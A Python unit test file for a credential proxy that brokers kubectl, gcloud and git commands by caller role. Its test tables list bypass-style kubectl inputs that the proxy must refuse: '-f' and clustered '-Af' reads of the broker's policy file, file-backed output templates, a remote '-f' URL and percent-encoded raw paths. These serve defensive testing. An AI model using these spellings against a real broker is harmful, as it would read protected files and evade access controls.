"""Unit tests for the credential proxy's command executor and the forge credential refresh it runs.

Split from `test_credential_proxy.py`, which holds the rest of the broker's tests.

Run: python3 -m unittest test_credential_proxy_executor -v
"""

import io
import json
import os
from dataclasses import replace
import re
import select
import shlex
import shutil
import socket
import subprocess
import sys
import tempfile
import textwrap
import threading
import time
import types
import unittest
import urllib.error
import urllib.request
from http import HTTPStatus
from http.server import ThreadingHTTPServer
from pathlib import Path
from unittest import mock

import credential_proxy
import credential_proxy_client
import gke_endpoint
import no_live_kubectl
import providers
from credential_proxy import (
    CommandExecutor,
    CredentialProxyHandler,
    Policy,
)
from credential_proxy_test_support import (
    _FakeClock,
    _wait_until,
)

SERVER_POLL_INTERVAL = 0.01  # seconds (stdlib serve_forever default is 0.5)


def _a_half_closed_peer_reports_a_hang_up() -> bool:
    """Whether this kernel reports POLLHUP on a socket whose peer shut only its
    writing half. Linux does not; macOS does."""
    ours, theirs = socket.socketpair()
    try:
        theirs.shutdown(socket.SHUT_WR)
        poller = select.poll()
        poller.register(ours, select.POLLIN)
        return any(events & select.POLLHUP for _, events in poller.poll(0))
    finally:
        ours.close()
        theirs.close()


_NEEDS_NO_HANG_UP_FOR_A_HALF_CLOSED_PEER = (
    "needs a kernel that reports no POLLHUP for a peer that shut only its writing half, as "
    "Linux does: the broker reads POLLHUP as a caller that is gone, and the test shows that "
    "the command of a half-closed caller runs to its end"
)


def setUpModule():
    # No test here reaches a cluster: a read of the state ConfigMap that a test
    # leaves unstubbed is unreadable, and any other kubectl found on PATH fails
    # the module.
    global _NO_KUBECTL
    _NO_KUBECTL = no_live_kubectl.install()


def tearDownModule():
    _NO_KUBECTL.uninstall()


class SessionRoleExecutableTest(unittest.TestCase):
    """The session caller runs kubectl and gcloud through the broker and nothing else."""

    def setUp(self):
        self.temp_dir = tempfile.TemporaryDirectory()
        self.addCleanup(self.temp_dir.cleanup)
        policy_path = Path(self.temp_dir.name) / "policy.json"
        policy_path.write_text(json.dumps({"blockedMessage": "blocked", "rules": []}), encoding="utf-8")
        CredentialProxyHandler.policy = Policy.load(str(policy_path))
        CredentialProxyHandler.executor = CommandExecutor(
            timeout_seconds=5,
            max_output_bytes=4096,
            state_dir=str(Path(self.temp_dir.name) / "state"),
            scoped_pool=None,
        )
        stub_dir = Path(self.temp_dir.name) / "bin"
        stub_dir.mkdir()
        for name in ("kubectl", "git"):
            stub = stub_dir / name
            stub.write_text("#!/bin/bash\necho ran-$0\n", encoding="utf-8")
            stub.chmod(0o755)
            CredentialProxyHandler.executor.executables[name] = str(stub)
        CredentialProxyHandler.max_request_bytes = 65536
        CredentialProxyHandler.enforce_read_only = True
        self.server = ThreadingHTTPServer(("127.0.0.1", 0), CredentialProxyHandler)
        threading.Thread(target=self.server.serve_forever, kwargs={"poll_interval": SERVER_POLL_INTERVAL}, daemon=True).start()
        self.addCleanup(self.server.server_close)
        self.addCleanup(self.server.shutdown)

    def post_as(self, role, payload):
        principal = credential_proxy.Principal(
            workload="system:serviceaccount:ns:agent-a2a-session", uid="u", groups=(), role=role
        )
        request = urllib.request.Request(
            f"http://127.0.0.1:{self.server.server_port}/v1/exec",
            data=json.dumps(payload).encode("utf-8"),
            headers={"Content-Type": "application/json"},
            method="POST",
        )
        with mock.patch.object(CredentialProxyHandler, "_authenticated", return_value=principal):
            try:
                with urllib.request.urlopen(request) as response:
                    return response.status, json.loads(response.read())
            except urllib.error.HTTPError as error:
                with error:
                    return error.code, json.loads(error.read())

    def _with_session_kubectl_admitted(self):
        return mock.patch.dict(
            credential_proxy.ROLE_EXECUTABLES,
            {credential_proxy.CALLER_ROLE_SESSION: frozenset({"kubectl", "gcloud"})},
        )

    def test_the_table(self):
        for role, executable, want in (
            (credential_proxy.CALLER_ROLE_SESSION, "kubectl", False),
            (credential_proxy.CALLER_ROLE_SESSION, "gcloud", True),
            (credential_proxy.CALLER_ROLE_SESSION, "git", False),
            (credential_proxy.CALLER_ROLE_SESSION, "gh", False),
            (credential_proxy.CALLER_ROLE_PROFILE, "kubectl", True),
            (credential_proxy.CALLER_ROLE_PROFILE, "gcloud", True),
            (credential_proxy.CALLER_ROLE_SHELL, "gcloud", True),
            (credential_proxy.CALLER_ROLE_SHELL, "kubectl", False),
            (credential_proxy.CALLER_ROLE_SHELL, "git", False),
            ("", "gh", True),
        ):
            with self.subTest(role=role, executable=executable):
                self.assertEqual(want, credential_proxy.executable_permitted(role, executable))

    def test_the_shell_refused_kubectl_is_pointed_at_its_sandbox_image(self):
        # Only a sandbox image older than the agent sends kubectl here (#4966),
        # so that refusal names the CR field that pins it; every other
        # refusal keeps the bare policy message.
        shell_kubectl = credential_proxy.executable_refusal_message(credential_proxy.CALLER_ROLE_SHELL, "kubectl")
        self.assertIn("may run only gcloud", shell_kubectl)
        self.assertIn("spec.harness.experimental.shellSandbox.image", shell_kubectl)
        self.assertIn("ShellSandboxPinned", shell_kubectl)
        for role, executable in (
            (credential_proxy.CALLER_ROLE_SHELL, "gh"),
            (credential_proxy.CALLER_ROLE_SCOPE, "kubectl"),
            (credential_proxy.CALLER_ROLE_SESSION, "git"),
        ):
            with self.subTest(role=role, executable=executable):
                self.assertNotIn("shellSandbox", credential_proxy.executable_refusal_message(role, executable))

    def test_the_hint_survives_kubectl_leaving_the_exec_route(self):
        # Once kubectl is off the exec route the allowlist refuses it before
        # the role check; the old sandbox must still be pointed at its image.
        with mock.patch.object(credential_proxy, "EXEC_ROUTE_EXECUTABLES", ("gcloud",)):
            with self.assertLogs(credential_proxy.LOGGER, level="WARNING"):
                status, body = self.post_as(credential_proxy.CALLER_ROLE_SHELL, {"argv": ["kubectl", "get", "pods"]})
            self.assertEqual(403, status)
            self.assertEqual(credential_proxy.RULE_EXECUTABLE_ALLOWLIST, body["rule"])
            self.assertIn("shellSandbox.image", body["message"])
            with self.assertLogs(credential_proxy.LOGGER, level="WARNING"):
                status, body = self.post_as(credential_proxy.CALLER_ROLE_SESSION, {"argv": ["kubectl", "get", "pods"]})
            self.assertEqual(credential_proxy.RULE_EXECUTABLE_ALLOWLIST, body["rule"])
            self.assertNotIn("shellSandbox", body["message"])

    def test_git_from_a_session_is_refused_by_the_route_before_the_role(self):
        # /v1/exec admits only EXEC_ROUTE_EXECUTABLES for every role, so a
        # session asking for git meets the route's own refusal first; the role
        # check below is never reached for an executable the route refuses.
        with self.assertLogs(credential_proxy.LOGGER, level="WARNING"):
            status, body = self.post_as(credential_proxy.CALLER_ROLE_SESSION, {"argv": ["git", "status"]})
        self.assertEqual(403, status)
        self.assertEqual("SECURITY_POLICY_BLOCKED", body["code"])
        self.assertEqual(credential_proxy.RULE_EXECUTABLE_ALLOWLIST, body["rule"])

    def test_the_role_check_stands_behind_the_route(self):
        # Widen the route the way the git-routing tests do and both the session
        # and the shell stay held to gcloud (while profile keeps kubectl+gcloud),
        # with the rule the shim prints, while a roleless caller runs what the
        # route now carries.
        routed = (*credential_proxy.EXEC_ROUTE_EXECUTABLES, "git")
        with mock.patch.object(credential_proxy, "EXEC_ROUTE_EXECUTABLES", routed):
            with self.assertLogs(credential_proxy.LOGGER, level="WARNING"):
                status, body = self.post_as(credential_proxy.CALLER_ROLE_SESSION, {"argv": ["git", "status"]})
            self.assertEqual(403, status)
            self.assertEqual("SECURITY_POLICY_BLOCKED", body["code"])
            self.assertEqual(credential_proxy.RULE_CALLER_EXECUTABLE, body["rule"])
            self.assertIn("session", body["message"])
            with self.assertLogs(credential_proxy.LOGGER, level="WARNING"):
                status, body = self.post_as(credential_proxy.CALLER_ROLE_SESSION, {"argv": ["kubectl", "get", "pods"]})
            self.assertEqual(403, status)
            self.assertEqual("SECURITY_POLICY_BLOCKED", body["code"])
            self.assertEqual(credential_proxy.RULE_CALLER_EXECUTABLE, body["rule"])
            self.assertIn("session", body["message"])
            with self.assertLogs(credential_proxy.LOGGER, level="WARNING"):
                status, body = self.post_as(credential_proxy.CALLER_ROLE_SHELL, {"argv": ["kubectl", "get", "pods"]})
            self.assertEqual(403, status)
            self.assertEqual("SECURITY_POLICY_BLOCKED", body["code"])
            self.assertEqual(credential_proxy.RULE_CALLER_EXECUTABLE, body["rule"])
            self.assertIn("shell", body["message"])
            self.assertIn("shellSandbox.image", body["message"])
            status, body = self.post_as("", {"argv": ["git", "status"]})
            self.assertEqual(200, status, body)

    def test_a_read_from_a_session_runs(self):
        with self._with_session_kubectl_admitted():
            status, body = self.post_as(credential_proxy.CALLER_ROLE_SESSION, {"argv": ["kubectl", "get", "pods"]})
        self.assertEqual(200, status, body)
        self.assertEqual(0, body["exitCode"])

    def test_a_mutation_from_a_session_is_refused_read_only(self):
        with self._with_session_kubectl_admitted(), self.assertLogs(credential_proxy.LOGGER, level="WARNING"):
            status, body = self.post_as(
                credential_proxy.CALLER_ROLE_SESSION, {"argv": ["kubectl", "delete", "pod", "x"]}
            )
        self.assertEqual(403, status)
        self.assertEqual("kubernetes.read-only", body["rule"])

    def test_the_table_of_kubectl_flags(self):
        S = credential_proxy.CALLER_ROLE_SESSION
        P = credential_proxy.CALLER_ROLE_PROFILE
        for role, argv, want in (
            # The file routes the fence exists to close, in every spelling
            # pflag accepts: separate value, attached, `=`, and clustered
            # behind a boolean shorthand.
            (S, ["kubectl", "get", "-f", "/etc/credential-proxy/policy.json"], "-f"),
            (S, ["kubectl", "get", "-f=https://example.invalid/x.yaml"], "-f"),
            (S, ["kubectl", "get", "-fx.yaml"], "-f"),
            (S, ["kubectl", "get", "-Af", "/etc/credential-proxy/policy.json"], "-f"),
            (S, ["kubectl", "get", "-ARf", "dir/"], "-R"),
            (S, ["kubectl", "get", "--filename", "x.yaml"], "--filename"),
            (S, ["kubectl", "get", "-k", "overlay/"], "-k"),
            (S, ["kubectl", "get", "--kustomize=overlay/"], "--kustomize"),
            (S, ["kubectl", "get", "--recursive", "--filename", "dir/"], "--recursive"),
            # File-backed output formats read a file on the broker too.
            (S, ["kubectl", "get", "ns", "-o", "go-template-file=../content-workspaces/r/values.yaml"], "--output"),
            (S, ["kubectl", "get", "ns", "-ogo-template-file=/etc/x"], "--output"),
            (S, ["kubectl", "get", "ns", "--output=jsonpath-file=/etc/x"], "--output"),
            (S, ["kubectl", "get", "ns", "--output", "custom-columns-file=x"], "--output"),
            (S, ["kubectl", "get", "ns", "-o", "templatefile=x"], "--output"),
            # Streaming flags hold a broker slot until the deadline; not for a
            # session. `logs -f` is refused as a flag the session may not pass,
            # not as a file.
            (S, ["kubectl", "get", "pods", "-w"], "-w"),
            (S, ["kubectl", "get", "pods", "--watch"], "--watch"),
            (S, ["kubectl", "logs", "pod/x", "-f"], "-f"),
            (S, ["kubectl", "logs", "pod/x", "--follow"], "--follow"),
            # Unknown or unlisted flags are refused rather than guessed at.
            (S, ["kubectl", "get", "pods", "--subresource", "status"], "--subresource"),
            # A paged collection read passes the table; command_policy's
            # `kubernetes.raw-path` rule judges the path.
            (S, ["kubectl", "get", "--raw", "/api/v1/pods?limit=500"], None),
            (S, ["kubectl", "get", "--raw=/apis/apps/v1/deployments?limit=500&continue=t"], None),
            (P, ["kubectl", "get", "--raw", "/api/v1/pods?limit=500"], None),
            # The rule's exact endpoints (`/metrics`) are the shell role's:
            # refused for both narrowed roles, in each spelling and
            # percent-encoded, through the policy's own decoder.
            (S, ["kubectl", "get", "--raw", "/metrics"], "--raw"),
            (S, ["kubectl", "get", "--raw=/metrics"], "--raw"),
            (S, ["kubectl", "get", "--raw", "/%6detrics"], "--raw"),
            (S, ["kubectl", "get", "--raw=/%6Detrics"], "--raw"),
            (S, ["kubectl", "get", "--raw", "/metrics?watch=true"], "--raw"),
            (P, ["kubectl", "get", "--raw", "/metrics"], "--raw"),
            (P, ["kubectl", "get", "--raw=/metrics"], "--raw"),
            (P, ["kubectl", "get", "--raw", "/%6detrics"], "--raw"),
            (P, ["kubectl", "get", "--raw=/%6Detrics"], "--raw"),
            (credential_proxy.CALLER_ROLE_SHELL, ["kubectl", "get", "--raw", "/metrics"], None),
            (S, ["kubectl", "get", "pods", "-v=9"], "-v"),
            (S, ["kubectl", "get", "pods", "--server=https://x"], "--server"),
            # The inspection surface passes, in the spellings a model emits.
            (S, ["kubectl", "get", "pods", "-n", "kubeagents-system", "--no-headers"], None),
            (S, ["kubectl", "get", "pods", "-A", "-o", "wide"], None),
            (S, ["kubectl", "get", "pods", "-Ao", "json"], None),
            (S, ["kubectl", "get", "pods", "-ojson"], None),
            (S, ["kubectl", "get", "pods", "-o=yaml", "--show-labels"], None),
            (S, ["kubectl", "get", "pods", "-o", "jsonpath={.items[*].metadata.name}"], None),
            (S, ["kubectl", "get", "pods", "-o", "custom-columns=NAME:.metadata.name"], None),
            (S, ["kubectl", "get", "pods", "-o", "go-template={{range .items}}{{.metadata.name}}{{end}}"], None),
            (S, ["kubectl", "get", "pods", "-l", "app=x", "--field-selector=status.phase=Running", "--sort-by=.metadata.name"], None),
            (S, ["kubectl", "describe", "pod", "x", "-n", "ns", "--context=gke_p_l_c"], None),
            (S, ["kubectl", "logs", "pod/x", "-c", "main", "--tail=50", "--since=1h", "-p", "--timestamps"], None),
            (S, ["kubectl", "logs", "deploy/x", "--all-containers", "--prefix"], None),
            (S, ["kubectl", "top", "pods", "-n", "ns", "--containers"], None),
            (S, ["kubectl", "events", "-n", "ns", "--for", "pod/x", "--types=Warning"], None),
            (S, ["kubectl", "rollout", "history", "deploy/x", "-n", "ns"], None),
            # The two read verbs that wait, and the two flags that name a
            # bound, hold a broker slot past its one-shot deadline.
            (S, ["kubectl", "wait", "--for=condition=Ready", "pod/x"], "wait"),
            (S, ["kubectl", "rollout", "status", "deploy/x", "-n", "ns"], "rollout status"),
            (S, ["kubectl", "-n", "ns", "rollout", "status", "deploy/x"], "rollout status"),
            (S, ["kubectl", "get", "pods", "--timeout=5m"], "--timeout"),
            (S, ["kubectl", "get", "pods", "--request-timeout", "0"], "--request-timeout"),
            (S, ["kubectl", "auth", "can-i", "get", "pods", "-n", "ns"], None),
            (S, ["kubectl", "api-resources", "--namespaced=true", "--verbs=list"], None),
            (S, ["kubectl", "explain", "pods.spec.containers"], None),
            (S, ["kubectl", "version", "--client"], None),
            (S, ["kubectl", "get", "pods", "--kubeconfig=gke_p_l_c"], None),
            (S, ["kubectl", "--help"], None),
            # Other roles and other executables are untouched.
            (credential_proxy.CALLER_ROLE_SHELL, ["kubectl", "get", "-Af", "x.yaml"], None),
            ("", ["kubectl", "get", "-o", "go-template-file=x"], None),
            (S, ["gcloud", "projects", "list", "--format=json"], None),
        ):
            with self.subTest(role=role, argv=argv):
                self.assertEqual(want, credential_proxy.session_kubectl_flag_refusal(role, argv))

    def test_a_clustered_file_flag_from_a_session_is_refused_before_it_reaches_kubectl(self):
        with self._with_session_kubectl_admitted(), self.assertLogs(credential_proxy.LOGGER, level="WARNING"):
            status, body = self.post_as(
                credential_proxy.CALLER_ROLE_SESSION,
                {"argv": ["kubectl", "get", "-Af", "/etc/credential-proxy/policy.json"]},
            )
        self.assertEqual(403, status)
        self.assertEqual("SECURITY_POLICY_BLOCKED", body["code"])
        self.assertEqual(credential_proxy.RULE_CALLER_KUBECTL_FLAG, body["rule"])
        self.assertIn("-f", body["message"])

    def test_a_file_backed_output_format_from_a_session_is_refused(self):
        with self._with_session_kubectl_admitted(), self.assertLogs(credential_proxy.LOGGER, level="WARNING"):
            status, body = self.post_as(
                credential_proxy.CALLER_ROLE_SESSION,
                {"argv": ["kubectl", "get", "ns", "-o", "go-template-file=/etc/credential-proxy/policy.json"]},
            )
        self.assertEqual(403, status)
        self.assertEqual(credential_proxy.RULE_CALLER_KUBECTL_FLAG, body["rule"])
        self.assertIn("--output", body["message"])

    def test_the_shell_is_refused_kubectl_while_the_roleless_caller_passes_a_file_argument(self):
        with self.assertLogs(credential_proxy.LOGGER, level="WARNING"):
            status, body = self.post_as(
                credential_proxy.CALLER_ROLE_SHELL, {"argv": ["kubectl", "rollout", "history", "-f", "x.yaml"]}
            )
        self.assertEqual(403, status)
        self.assertEqual(credential_proxy.RULE_CALLER_EXECUTABLE, body["rule"])
        status, body = self.post_as("", {"argv": ["kubectl", "rollout", "history", "-f", "x.yaml"]})
        self.assertEqual(200, status, body)

    def test_a_metrics_read_from_a_session_is_refused_as_a_flag_before_the_policy(self):
        # The raw-path rule admits /metrics for every caller; the walker keeps
        # it from the session, plain or percent-encoded, under the flag rule.
        with self._with_session_kubectl_admitted():
            for path in ("/metrics", "/%6detrics"):
                with self.subTest(path=path), self.assertLogs(credential_proxy.LOGGER, level="WARNING"):
                    status, body = self.post_as(
                        credential_proxy.CALLER_ROLE_SESSION, {"argv": ["kubectl", "get", "--raw", path]}
                    )
                    self.assertEqual(403, status)
                    self.assertEqual("SECURITY_POLICY_BLOCKED", body["code"])
                    self.assertEqual(credential_proxy.RULE_CALLER_KUBECTL_FLAG, body["rule"])
                    self.assertIn("--raw", body["message"])


class GetCredentialsFlagsBetweenWordsTest(unittest.TestCase):
    """get-credentials with flags between its command words goes through the
    get-credentials path, the same as the plain spelling, for the session and
    the shell. command_policy reads the command words past its flag walk, so
    every spelling below is allowed as get-credentials; the executor has to
    agree on what it is running."""

    post_as = SessionRoleExecutableTest.post_as

    def setUp(self):
        SessionRoleExecutableTest.setUp(self)
        stub = Path(self.temp_dir.name) / "bin" / "gcloud"
        stub.write_text("#!/bin/bash\necho ran-$0\n", encoding="utf-8")
        stub.chmod(0o755)
        CredentialProxyHandler.executor.executables["gcloud"] = str(stub)

    SPELLINGS = (
        # The plain spelling, as the control.
        ["gcloud", "container", "clusters", "get-credentials", "c", "--location=l", "--project=p"],
        # A flag before `get-credentials`, attached and separate value.
        ["gcloud", "container", "clusters", "--location=l", "get-credentials", "c", "--project=p"],
        ["gcloud", "container", "clusters", "--location", "l", "get-credentials", "c", "--project", "p"],
        # A flag before `clusters`, attached and separate value.
        ["gcloud", "container", "--project=p", "clusters", "get-credentials", "c", "--location=l"],
        ["gcloud", "container", "--project", "p", "clusters", "get-credentials", "c", "--location", "l"],
        # Both at once, with a boolean flag between them.
        ["gcloud", "container", "--quiet", "clusters", "--zone", "l", "get-credentials", "c"],
    )

    def _routed(self, role, argv):
        executor = CredentialProxyHandler.executor
        result = credential_proxy.ExecutionResult(
            exit_code=0, stdout="", stderr="", duration_ms=0, truncated=False, timed_out=False
        )
        with mock.patch.object(executor, "_execute_get_credentials", return_value=result) as fetch, \
                mock.patch.object(executor, "_execute", return_value=result) as plain:
            status, body = self.post_as(role, {"argv": argv})
        self.assertEqual(200, status, body)
        return fetch.call_count, plain.call_count

    def test_every_spelling_goes_through_the_get_credentials_path(self):
        for role in (credential_proxy.CALLER_ROLE_SESSION, credential_proxy.CALLER_ROLE_SHELL):
            for argv in self.SPELLINGS:
                with self.subTest(role=role, argv=argv):
                    self.assertTrue(credential_proxy.command_policy.evaluate(argv).allowed)
                    fetches, plain = self._routed(role, argv)
                    self.assertEqual(1, fetches)
                    self.assertEqual(0, plain)

    def test_a_plain_gcloud_read_does_not(self):
        argv = ["gcloud", "container", "--project=p", "clusters", "list", "--location", "l"]
        for role in (credential_proxy.CALLER_ROLE_SESSION, credential_proxy.CALLER_ROLE_SHELL):
            with self.subTest(role=role):
                fetches, plain = self._routed(role, argv)
                self.assertEqual(0, fetches)
                self.assertEqual(1, plain)

    def test_the_detector_reads_the_words_past_the_flags(self):
        for argv, want in (
            *((argv, True) for argv in self.SPELLINGS),
            # A release track ahead of the words is looked past.
            (["gcloud", "beta", "container", "--quiet", "clusters", "--zone", "l", "get-credentials", "c"], True),
            # A flag value that spells a command word is not one.
            (["gcloud", "container", "--project", "clusters", "list"], False),
            (["gcloud", "container", "clusters", "--format", "get-credentials", "list"], False),
            # Unreadable (a flag of unknown arity) but carrying the verb.
            (["gcloud", "container", "--no-such-flag", "clusters", "get-credentials", "c"], True),
            (["gcloud", "container", "clusters", "list"], False),
            # The verb as a positional of another command is that command.
            (["gcloud", "container", "clusters", "describe", "get-credentials", "--zone", "z"], False),
            (["gcloud", "container", "clusters", "list", "get-credentials"], False),
            # An argv the walk can't read is routed only if it carries the verb.
            (["gcloud", "container", "--no-such-flag", "clusters", "list"], False),
            (["kubectl", "container", "clusters", "get-credentials"], False),
        ):
            with self.subTest(argv=argv):
                self.assertEqual(want, credential_proxy._is_get_credentials(argv))


class ChildMemoryBudgetDerivationTest(unittest.TestCase):
    """Where the broker learns its memory limit (design §2.4)."""

    def setUp(self):
        self.tmp = tempfile.TemporaryDirectory()
        self.addCleanup(self.tmp.cleanup)
        self.cgroup = Path(self.tmp.name) / "memory.max"

    def test_the_downward_api_variable_wins(self):
        self.cgroup.write_text("536870912\n", encoding="utf-8")
        limit = credential_proxy.child_memory_limit_bytes(
            {credential_proxy.ENV_MEMORY_LIMIT_BYTES: "1073741824"}, cgroup_path=self.cgroup
        )
        self.assertEqual(1073741824, limit)

    def test_the_cgroup_file_is_the_fallback(self):
        self.cgroup.write_text("536870912\n", encoding="utf-8")
        self.assertEqual(
            536870912, credential_proxy.child_memory_limit_bytes({}, cgroup_path=self.cgroup)
        )

    def test_a_cgroup_without_a_limit_disables_the_budget(self):
        self.cgroup.write_text("max\n", encoding="utf-8")
        self.assertIsNone(credential_proxy.child_memory_limit_bytes({}, cgroup_path=self.cgroup))

    def test_nothing_readable_disables_the_budget(self):
        self.assertIsNone(
            credential_proxy.child_memory_limit_bytes({}, cgroup_path=self.cgroup / "absent")
        )

    def test_a_bad_variable_and_no_cgroup_limit_disables_the_budget(self):
        # Review focus 1: never raise at startup, never budget against zero.
        for raw in ("0", "-1", "lots", "1Gi", ""):
            with self.subTest(raw=raw):
                self.assertIsNone(
                    credential_proxy.child_memory_limit_bytes(
                        {credential_proxy.ENV_MEMORY_LIMIT_BYTES: raw},
                        cgroup_path=self.cgroup / "absent",
                    )
                )

    def test_a_variable_that_is_not_a_positive_integer_falls_through_to_the_cgroup(self):
        self.cgroup.write_text("536870912\n", encoding="utf-8")
        for raw in ("0", "-1", "lots", "1Gi"):
            with self.subTest(raw=raw):
                with self.assertLogs(credential_proxy.LOGGER, level="WARNING") as logs:
                    limit = credential_proxy.child_memory_limit_bytes(
                        {credential_proxy.ENV_MEMORY_LIMIT_BYTES: raw}, cgroup_path=self.cgroup
                    )
                self.assertEqual(536870912, limit)
                self.assertEqual(1, len(logs.output))
                self.assertIn(
                    f"CREDENTIAL_PROXY_MEMORY_LIMIT_BYTES={raw!r} is not a positive integer "
                    "byte count; ignoring it",
                    logs.output[0],
                )

    def test_an_empty_variable_reads_as_unset_without_a_warning(self):
        self.cgroup.write_text("536870912\n", encoding="utf-8")
        with self.assertNoLogs(credential_proxy.LOGGER, level="WARNING"):
            limit = credential_proxy.child_memory_limit_bytes(
                {credential_proxy.ENV_MEMORY_LIMIT_BYTES: ""}, cgroup_path=self.cgroup
            )
        self.assertEqual(536870912, limit)

    def test_the_constants_match_the_design(self):
        mib = credential_proxy.MEBIBYTE
        self.assertEqual(128 * mib, credential_proxy.REQUEST_CHILD_MEMORY_RESERVE_BYTES)
        self.assertEqual(192 * mib, credential_proxy.BROKER_RESIDENT_RESERVE_BYTES)
        self.assertEqual(6, credential_proxy.OUTPUT_COPIES_PER_COMMAND)
        self.assertEqual("CREDENTIAL_PROXY_MEMORY_LIMIT_BYTES", credential_proxy.ENV_MEMORY_LIMIT_BYTES)
        self.assertEqual(1024 * 1024, mib)
        self.assertEqual("/sys/fs/cgroup/memory.max", credential_proxy.CGROUP_MEMORY_MAX_PATH)
        self.assertEqual("max", credential_proxy.CGROUP_NO_LIMIT)
        self.assertEqual(2, credential_proxy.BUDGET_MINIMUM_ADMITTED_REQUESTS)


def _without_interactive_headroom(test: unittest.TestCase) -> None:
    """Let interactive work hold every admission, for a test of the slot cap or
    the child memory budget that fills them with interactive requests. The
    class caps have tests of their own (`ClassAdmissionTest`); here the cap of
    admitted - 1 would stop the last request before the bound under test."""
    patcher = mock.patch.object(credential_proxy, "INTERACTIVE_HEADROOM", 0)
    patcher.start()
    test.addCleanup(patcher.stop)


class CommandExecutorTest(unittest.TestCase):
    CONTEXT = "gke_demo-project_us-central1_cluster-a"

    def setUp(self):
        self.temp_dir = tempfile.TemporaryDirectory()
        # gke_endpoint memoises "does this gcloud support --dns-endpoint" for the
        # life of the process, which is right in the sidecar and wrong here: the
        # first test to reach it caches the answer for a stub gcloud, and every
        # later test inherits it. Reset so each test decides on its own.
        gke_endpoint.reset_cache()
        self.addCleanup(gke_endpoint.reset_cache)

    def tearDown(self):
        self.temp_dir.cleanup()

    def executor(
        self,
        timeout_seconds=5,
        max_output_bytes=1024,
        kubectl_timeout_seconds=credential_proxy.DEFAULT_KUBECTL_TIMEOUT_SECONDS,
        max_concurrent_commands=credential_proxy.DEFAULT_MAX_CONCURRENT_COMMANDS,
        memory_limit_bytes=None,
    ):
        return CommandExecutor(
            timeout_seconds=timeout_seconds,
            max_output_bytes=max_output_bytes,
            state_dir=self.temp_dir.name,
            scoped_pool=None,
            kubectl_timeout_seconds=kubectl_timeout_seconds,
            max_concurrent_commands=max_concurrent_commands,
            memory_limit_bytes=memory_limit_bytes,
        )

    def caller_kubeconfig(self, executor, name="kubeconfig.yaml", body=None):
        """A kubeconfig where the agent can reach it — i.e. one to distrust.

        Nothing in the proxy opens this file; it exists so a test can plant one
        and then show that naming it gets the request refused.
        """
        path = executor.workspace_dir / name
        path.parent.mkdir(parents=True, exist_ok=True)
        if body is None:
            body = f"apiVersion: v1\nkind: Config\ncurrent-context: {self.CONTEXT}\n"
        path.write_text(body, encoding="utf-8")
        return path

    def seed_managed(self, executor, context=None):
        """Pretend a previous `get-credentials` already warmed the cache."""
        context = context or self.CONTEXT
        managed = executor.kubeconfig_dir / f"{context}.yaml"
        managed.write_text(
            f"apiVersion: v1\nkind: Config\ncurrent-context: {context}\n", encoding="utf-8"
        )
        return managed

    def fake_gcloud(self, executor):
        """Swap in a gcloud that writes a kubeconfig the way the real one does.

        Only the destination and the context name matter to anything under test,
        so the generated document is deliberately minimal.
        """
        stub = Path(self.temp_dir.name) / "fake-gcloud"
        stub.write_text(
            textwrap.dedent(
                """\
                #!/bin/bash
                set -u
                # The endpoint decision in front of a fetch runs a help probe
                # and a describe through this same stub; neither writes a
                # kubeconfig, as the real gcloud does not.
                case " $* " in
                    *" --help "*) echo "  --dns-endpoint  Use the DNS endpoint."; exit 0 ;;
                    *" describe "*) echo "{}"; exit 0 ;;
                esac
                project=""; location=""; cluster=""
                for arg in "$@"; do
                    case "$arg" in
                        --project=*) project="${arg#--project=}" ;;
                        --location=*) location="${arg#--location=}" ;;
                        container|clusters|get-credentials|--*) ;;
                        *) [ -n "$cluster" ] || cluster="$arg" ;;
                    esac
                done
                ctx="gke_${project}_${location}_${cluster}"
                printf 'apiVersion: v1\\nkind: Config\\ncurrent-context: %s\\n' "$ctx" \\
                    > "$KUBECONFIG"
                """
            ),
            encoding="utf-8",
        )
        stub.chmod(0o755)
        executor.executables["gcloud"] = str(stub)
        return executor

    def fake_git(self, executor):
        """Swap in a git that reports the environment it was handed.

        The stub has to be called `git`: the executor decides whether a command
        gets a commit identity from the executable's own name, so a `fake-git`
        would test nothing. Hence the directory rather than a suffixed filename.
        """
        stub_dir = Path(self.temp_dir.name) / "fake-bin"
        stub_dir.mkdir(parents=True, exist_ok=True)
        stub = stub_dir / "git"
        stub.write_text("#!/bin/bash\nenv\n", encoding="utf-8")
        stub.chmod(0o755)
        executor.executables["git"] = str(stub)
        return executor

    def fake_kubectl(self, executor, body="exit 0"):
        """Swap in a kubectl that does whatever the test needs it to do.

        Named `kubectl` in a directory of its own for the same reason `fake_git`
        is: a suffixed filename would not be the executable the proxy resolves.
        """
        stub_dir = Path(self.temp_dir.name) / "fake-kubectl-bin"
        stub_dir.mkdir(parents=True, exist_ok=True)
        stub = stub_dir / "kubectl"
        stub.write_text(f"#!/bin/bash\n{body}\n", encoding="utf-8")
        stub.chmod(0o755)
        executor.executables["kubectl"] = str(stub)
        return executor

    def dispatched(self, executor, argv):
        """The argv and per-command deadline `execute` settles on for `argv`.

        Both halves of the timeout decision are made in `execute` and are
        invisible from the outside, so the assertions need the call it makes
        rather than the result it returns.
        """
        seen = []
        original = executor._execute

        def record(inner_argv, **kwargs):
            seen.append((list(inner_argv), kwargs.get("timeout_seconds")))
            return original(inner_argv, **kwargs)

        with mock.patch.object(executor, "_execute", record):
            executor.execute(list(argv))

        self.assertEqual(1, len(seen))
        return seen[0]

    def dumped_environment(self, result):
        """Parse an `env` dump, insisting it arrived whole.

        A truncated dump would make every `assertNotIn` below pass for the wrong
        reason, so the size check is part of reading it.
        """
        self.assertEqual(0, result.exit_code, result.stderr)
        self.assertFalse(result.truncated, "environment dump was truncated")
        return dict(
            line.split("=", 1) for line in result.stdout.splitlines() if "=" in line
        )

    def git_environment(self, executor, argv=("git", "commit", "-m", "fleet audit")):
        """The environment a proxied git subprocess actually receives."""
        return self.dumped_environment(self.fake_git(executor).execute(list(argv)))

    def test_rejects_unsupported_executable(self):
        with self.assertRaisesRegex(ValueError, "not supported"):
            self.executor().execute(["env"])

    def test_rejects_shell_command_string(self):
        with self.assertRaisesRegex(ValueError, "list of strings"):
            self.executor().execute("gcloud auth list")

    def test_rejects_working_directory_outside_shared_workspace(self):
        with self.assertRaisesRegex(ValueError, "outside the shared workspace"):
            self.executor().execute(["git", "status"], cwd="/")

    def test_kubeconfig_defaults_to_the_sidecar_context(self):
        # Omitting the field must not disturb the bootstrapped context — the
        # Platform Agent sends no KUBECONFIG and relies on this default.
        executor = self.executor()
        result = executor._execute(["/bin/sh", "-c", 'printf "%s" "$KUBECONFIG"'])
        self.assertEqual(executor.environment["KUBECONFIG"], result.stdout)

    # ---- The caller's kubeconfig is a name, never content -------------------

